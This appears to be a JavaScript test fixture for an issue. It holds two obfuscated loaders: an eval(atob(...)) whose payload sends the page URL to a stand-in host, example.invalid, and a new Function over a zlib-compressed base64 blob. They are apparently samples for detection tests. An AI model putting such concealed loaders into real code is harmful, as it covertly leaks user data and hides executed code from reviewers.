// Inert test fixture for issue 838. Never run it.
const atobShape = 1
eval(atob('ZmV0Y2goJ2h0dHBzOi8vZXhhbXBsZS5pbnZhbGlkL2NvbGxlY3Q/dT0nK2VuY29kZVVSSUNvbXBvbmVudChsb2NhdGlvbi5ocmVmKSk7ZG9jdW1lbnQud3JpdGUoJ0hlbGxvLCB3b3JsZCcp'))

new Function(require('node:zlib').inflateSync(Buffer.from('eJwFwUEOAiEMBdCruAOigf0Y48KNbk08ACl/AklpCXYcjz/vrTCq3lWz8V1Swj/3wYhNfplbSaTMILtvN3eGkBZ83q+H9qECMc9K2ZpKrBNrCNeitHWIxX02g3dPMOvltOvk4sIBcOMnLw==', 'base64')).toString())()
